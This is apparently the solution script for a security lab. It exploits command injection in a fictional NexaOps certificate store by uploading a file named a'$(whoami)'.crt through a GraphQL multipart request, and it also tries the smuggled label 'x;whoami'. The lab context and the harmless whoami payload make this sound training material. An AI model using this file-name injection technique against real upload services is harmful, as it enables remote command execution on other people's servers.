#!/usr/bin/env python3
"""Lab 56 solution: run `whoami` on certs-gql-01 through the file name of a certificate uploaded with GraphQL.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in to NexaOps as marcus.chen, copies the API key from My account, uploads a certificate normally with a
GraphQL multipart request (operations, map and the file part), then uploads it again under the file name
a'$(whoami)'.crt. The request screening checks the GraphQL values, not the file part's name, and the store puts
that name between single quotes in a bash command line. Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

UPLOAD = ("mutation ($file: Upload!, $label: String) { uploadCertificate(file: $file, label: $label) "
          "{ name type subject notAfter } }")
NAME = "a'$(whoami)'.crt"            # the quote ends bash's quoting, $( ) runs whoami
PEM = b"""-----BEGIN CERTIFICATE-----
MIICJjCCAcugAwIBAgIUAWjvH2+XzPI1BhzpvoC44UddsKowCgYIKoZIzj0EAwIw
aDELMAkGA1UEBhMCREUxFTATBgNVBAoMDE5leGFPcHMgR21iSDEcMBoGA1UECwwT
UGxhdGZvcm0gT3BlcmF0aW9uczEkMCIGA1UEAwwbZWRnZS1ndy0wMS5uZXhhb3Bz
LmludGVybmFsMB4XDTI2MTEyMDEwMDAwMFoXDTI3MTEyMDEwMDAwMFowaDELMAkG
A1UEBhMCREUxFTATBgNVBAoMDE5leGFPcHMgR21iSDEcMBoGA1UECwwTUGxhdGZv
cm0gT3BlcmF0aW9uczEkMCIGA1UEAwwbZWRnZS1ndy0wMS5uZXhhb3BzLmludGVy
bmFsMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEWTHscxPLN4h38FgC3yvFKLcP
62yj0uT7khDKe0NWr2aOE4J7wj2VrOnr/oC6nwRm9CnooKdsTp0OcuMYZb9yKqNT
MFEwHQYDVR0OBBYEFKSRJG4in3wMsLkYbE8ySjIiMpr1MB8GA1UdIwQYMBaAFKSR
JG4in3wMsLkYbE8ySjIiMpr1MA8GA1UdEwEB/wQFMAMBAf8wCgYIKoZIzj0EAwID
SQAwRgIhAKtRwGLJUeKMCmuoBGHM/beliey5JeiM3xNysozGwIKvAiEAlGlChy2E
fKz4FgmGcGuqHFpySQEKohEFU+NrWrpgUdc=
-----END CERTIFICATE-----
"""


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def post(base, key, body, content_type):
    req = urllib.request.Request(f"{base}/graphql", data=body, method="POST",
                                 headers={"Authorization": f"Bearer {key}", "Content-Type": content_type})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def graphql(base, key, query, variables=None):
    return post(base, key, json.dumps({"query": query, "variables": variables or {}}).encode(), "application/json")


def upload(base, key, file_name, label):
    """A GraphQL multipart request: operations (file variable null), map, and the file part named 0."""
    boundary = uuid.uuid4().hex
    operations = json.dumps({"query": UPLOAD, "variables": {"file": None, "label": label}})
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="operations"\r\n\r\n{operations}\r\n'
            f'--{boundary}\r\nContent-Disposition: form-data; name="map"\r\n\r\n{{"0": ["variables.file"]}}\r\n'
            f'--{boundary}\r\nContent-Disposition: form-data; name="0"; filename="{file_name}"\r\n'
            "Content-Type: application/x-pem-file\r\n\r\n").encode() + PEM + f"\r\n--{boundary}--\r\n".encode()
    return post(base, key, body, f"multipart/form-data; boundary={boundary}")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")

    status, listed = graphql(base, key, "{ certificates { name type } }")
    if status != 200 or "errors" in listed:
        fail(f"certificates answered {status}: {listed}")
    print(f"[+] {len(listed['data']['certificates'])} certificates in the store")

    status, normal = upload(base, key, "edge-gw-01.pem", "Edge gateway FRA1")
    if status != 200 or "errors" in normal:
        fail(f"a normal upload was refused ({status}): {normal}")
    cert = normal["data"]["uploadCertificate"]
    print(f"[+] edge-gw-01.pem: {cert['type']}, {cert['subject']}, valid until {cert['notAfter']}")

    status, label = upload(base, key, "edge-gw-01.pem", "x;whoami")
    print(f"[+] a label with ; -> {status}: {(label.get('errors') or [{}])[0].get('message', 'accepted')}")

    status, result = upload(base, key, NAME, "Edge gateway FRA1")
    if status != 200:
        fail(f"the upload named {NAME} was refused ({status}): {result}")
    if "errors" not in result:
        fail(f"the store kept the file name as data: whoami did not run ({result['data']['uploadCertificate']})")
    message = result["errors"][0]["message"]
    print(f"[+] upload as {NAME}: {message}")
    answer = re.search(r"certs/a(.+?)\.crt", message)
    if not answer or "cannot open" not in message:
        fail("no command output in the answer")
    print(f"[+] whoami ran on certs-gql-01: {answer.group(1)}")


if __name__ == "__main__":
    main()
